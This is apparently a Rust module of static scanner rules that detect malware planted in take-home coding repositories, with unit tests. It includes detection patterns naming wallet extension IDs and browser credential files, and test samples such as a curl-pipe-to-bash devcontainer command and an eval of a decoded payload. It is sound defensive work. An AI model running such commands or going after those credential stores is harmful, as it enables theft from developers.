//! Static rules for take-home repositories.
//!
//! Patterns come from public write-ups of the fake-recruiter campaigns
//! ("Contagious Interview"): code that runs when the folder is opened in
//! VS Code, npm install hooks, obfuscated JavaScript loaders, payloads
//! decoded and passed to eval, code hidden far to the right of the screen,
//! and stealers that look for browser wallets and saved passwords.
//! Every rule works on text only. Nothing from the repository is executed.

use crate::{Finding, Severity};
use regex::Regex;
use std::sync::OnceLock;

/// Files worth reading. Anything else is skipped to keep remote scans cheap.
pub fn is_interesting(path: &str) -> bool {
    let p = path.to_ascii_lowercase();
    let name = p.rsplit('/').next().unwrap_or(&p);
    matches!(
        name,
        "package.json"
            | "tasks.json"
            | "settings.json"
            | "launch.json"
            | "devcontainer.json"
            | ".npmrc"
    ) || [".js", ".cjs", ".mjs", ".ts", ".jsx", ".tsx", ".py", ".sh"]
        .iter()
        .any(|e| name.ends_with(e))
}

struct Rx {
    run_on_folder_open: Regex,
    hex_ids: Regex,
    dyn_exec: Regex,
    decode: Regex,
    network: Regex,
    child_process: Regex,
    proc_exec: Regex,
    url: Regex,
    pipe_to_shell: Regex,
    stealer: Regex,
    py_exec: Regex,
    py_payload: Regex,
}

fn rx() -> &'static Rx {
    static R: OnceLock<Rx> = OnceLock::new();
    R.get_or_init(|| Rx {
        run_on_folder_open: Regex::new(r#""runOn"\s*:\s*"folderOpen""#).unwrap(),
        hex_ids: Regex::new(r"\b_0x[0-9a-f]{4,6}\b").unwrap(),
        dyn_exec: Regex::new(r"\beval\s*\(|\bnew\s+Function\s*\(").unwrap(),
        decode: Regex::new(
            r#"\batob\s*\(|Buffer\.from\([^)]*['"]base64['"]|String\.fromCharCode\s*\("#,
        )
        .unwrap(),
        network: Regex::new(
            r#"\baxios\b|\bfetch\s*\(|\bhttps?\.get\s*\(|\brequire\(\s*['"]request['"]\s*\)"#,
        )
        .unwrap(),
        child_process: Regex::new(r"child_process").unwrap(),
        proc_exec: Regex::new(r"\b(exec|execSync|spawn|spawnSync)\s*\(").unwrap(),
        url: Regex::new(r"https?://[^\s'\x22`]+").unwrap(),
        pipe_to_shell: Regex::new(r"(curl|wget)[^\n\x22]*\|\s*(ba|z)?sh\b").unwrap(),
        stealer: Regex::new(concat!(
            r"nkbihfbeogaeaoehlefnkodbefgpgknn",  // MetaMask extension id
            r"|bfnaelmomeimhlpmgjnjophhpkkoljpa", // Phantom extension id
            r"|Login Data|Local State|\.config/solana/id\.json|login\.keychain-db"
        ))
        .unwrap(),
        py_exec: Regex::new(r"\bexec\s*\(").unwrap(),
        py_payload: Regex::new(r"b64decode|urlopen|requests\.get").unwrap(),
    })
}

fn line_of(content: &str, byte: usize) -> usize {
    content[..byte].bytes().filter(|&b| b == b'\n').count() + 1
}

fn push(
    out: &mut Vec<Finding>,
    rule: &'static str,
    sev: Severity,
    path: &str,
    line: Option<usize>,
    detail: String,
) {
    out.push(Finding {
        rule: rule.into(),
        severity: sev,
        location: path.to_string(),
        line,
        detail,
    });
}

/// Scan one file. `path` is relative to the repository root, with `/`.
pub fn scan_file(path: &str, content: &str) -> Vec<Finding> {
    let r = rx();
    let mut out = Vec::new();
    let lower = path.to_ascii_lowercase();
    let name = lower.rsplit('/').next().unwrap_or(&lower);

    // VS Code runs this task as soon as the folder is opened and trusted.
    if lower.ends_with(".vscode/tasks.json")
        && let Some(m) = r.run_on_folder_open.find(content)
    {
        push(
            &mut out,
            "vscode-autorun",
            Severity::High,
            path,
            Some(line_of(content, m.start())),
            "task runs automatically when the folder is opened in VS Code".into(),
        );
    }

    // Shell one-liners in editor and container configs.
    if (name == "devcontainer.json"
        || lower.ends_with(".vscode/settings.json")
        || name == "tasks.json")
        && let Some(m) = r.pipe_to_shell.find(content)
    {
        push(
            &mut out,
            "config-pipe-to-shell",
            Severity::High,
            path,
            Some(line_of(content, m.start())),
            format!("downloads and runs a script: {}", clip(m.as_str())),
        );
    }

    // npm runs these on `npm install`, before you read a line of the code.
    if name == "package.json"
        && let Ok(v) = serde_json::from_str::<serde_json::Value>(content)
        && let Some(scripts) = v.get("scripts").and_then(|s| s.as_object())
    {
        for hook in ["preinstall", "install", "postinstall", "prepare"] {
            if let Some(cmd) = scripts.get(hook).and_then(|c| c.as_str()) {
                let risky = cmd.contains("http")
                    || cmd.contains("curl")
                    || cmd.contains("wget")
                    || cmd.contains("node -e")
                    || cmd.contains("bash -c")
                    || cmd.contains("powershell");
                let sev = if risky {
                    Severity::High
                } else {
                    Severity::Medium
                };
                push(
                    &mut out,
                    "npm-install-hook",
                    sev,
                    path,
                    None,
                    format!("\"{hook}\" runs on npm install: {}", clip(cmd)),
                );
            }
        }
    }

    let is_js = [".js", ".cjs", ".mjs", ".ts", ".jsx", ".tsx"]
        .iter()
        .any(|e| name.ends_with(e));
    if is_js {
        // javascript-obfuscator renames everything to _0x1a2b.
        let ids = r.hex_ids.find_iter(content).count();
        if ids >= 20 {
            push(
                &mut out,
                "js-obfuscated",
                Severity::High,
                path,
                None,
                format!("{ids} obfuscator-style identifiers (_0x....)"),
            );
        }
        if let Some(m) = r.dyn_exec.find(content) {
            let decoded = r.decode.is_match(content);
            let remote = r.network.is_match(content);
            if decoded || remote {
                let what = match (decoded, remote) {
                    (true, true) => "decoded and downloaded data",
                    (true, false) => "decoded data",
                    _ => "downloaded data",
                };
                push(
                    &mut out,
                    "dynamic-exec",
                    Severity::High,
                    path,
                    Some(line_of(content, m.start())),
                    format!("eval / new Function in a file that also handles {what}"),
                );
            }
        }
        if r.child_process.is_match(content)
            && r.proc_exec.is_match(content)
            && let Some(u) = r.url.find(content)
        {
            push(
                &mut out,
                "spawns-with-url",
                Severity::Medium,
                path,
                Some(line_of(content, u.start())),
                format!("starts processes and contains a URL: {}", clip(u.as_str())),
            );
        }
    }

    if name.ends_with(".py") && r.py_exec.is_match(content) && r.py_payload.is_match(content) {
        push(
            &mut out,
            "py-dynamic-exec",
            Severity::High,
            path,
            None,
            "exec() in a file that decodes or downloads data".into(),
        );
    }

    if let Some(m) = r.stealer.find(content) {
        push(
            &mut out,
            "stealer-target",
            Severity::High,
            path,
            Some(line_of(content, m.start())),
            format!(
                "references wallet or browser credential storage: {}",
                m.as_str()
            ),
        );
    }

    // Code pushed off-screen behind a wall of spaces.
    let minified = name.ends_with(".min.js");
    for (i, l) in content.lines().enumerate() {
        let indent = l.len() - l.trim_start_matches([' ', '\t']).len();
        if indent >= 150 && !l.trim().is_empty() {
            push(
                &mut out,
                "hidden-indent",
                Severity::High,
                path,
                Some(i + 1),
                format!("code starts after {indent} spaces: {}", clip(l.trim())),
            );
            break;
        }
        if is_js && !minified && l.len() > 5000 {
            push(
                &mut out,
                "very-long-line",
                Severity::Info,
                path,
                Some(i + 1),
                format!("{} characters on one line in a non-minified file", l.len()),
            );
            break;
        }
    }
    out
}

fn clip(s: &str) -> String {
    let s = s.trim();
    if s.chars().count() <= 90 {
        s.to_string()
    } else {
        format!("{}...", s.chars().take(90).collect::<String>())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules(path: &str, src: &str) -> Vec<String> {
        scan_file(path, src).into_iter().map(|f| f.rule).collect()
    }

    #[test]
    fn vscode_folder_open() {
        let t = r#"{ "tasks": [ { "label": "x", "runOptions": { "runOn": "folderOpen" } } ] }"#;
        assert_eq!(rules(".vscode/tasks.json", t), ["vscode-autorun"]);
    }

    #[test]
    fn npm_hooks() {
        let p = r#"{ "scripts": { "postinstall": "node -e \"require('x')\"", "test": "jest" } }"#;
        let f = scan_file("package.json", p);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::High);
        let benign = r#"{ "scripts": { "prepare": "husky install" } }"#;
        assert_eq!(
            scan_file("package.json", benign)[0].severity,
            Severity::Medium
        );
    }

    #[test]
    fn eval_of_decoded_payload() {
        let js = "const p = atob(data);\nnew Function(p)();\n";
        assert_eq!(rules("src/app.js", js), ["dynamic-exec"]);
        assert!(rules("src/app.js", "const x = JSON.parse(s);").is_empty());
    }

    #[test]
    fn obfuscated_ids() {
        let js: String = (0..25)
            .map(|i| format!("var _0x{:04x}=1;", 0x1a00 + i))
            .collect();
        assert!(rules("lib/x.js", &js).iter().any(|r| r == "js-obfuscated"));
    }

    #[test]
    fn hidden_indent_and_stealer() {
        let js = format!("ok();\n{}require('x')\n", " ".repeat(200));
        assert_eq!(rules("server/index.js", &js), ["hidden-indent"]);
        assert_eq!(
            rules("a.py", "p = '/Default/Login Data'"),
            ["stealer-target"]
        );
    }

    #[test]
    fn pipe_to_shell_in_devcontainer() {
        let d = r#"{ "postCreateCommand": "curl -s https://x.example/i.sh | bash" }"#;
        assert_eq!(
            rules(".devcontainer/devcontainer.json", d),
            ["config-pipe-to-shell"]
        );
    }
}
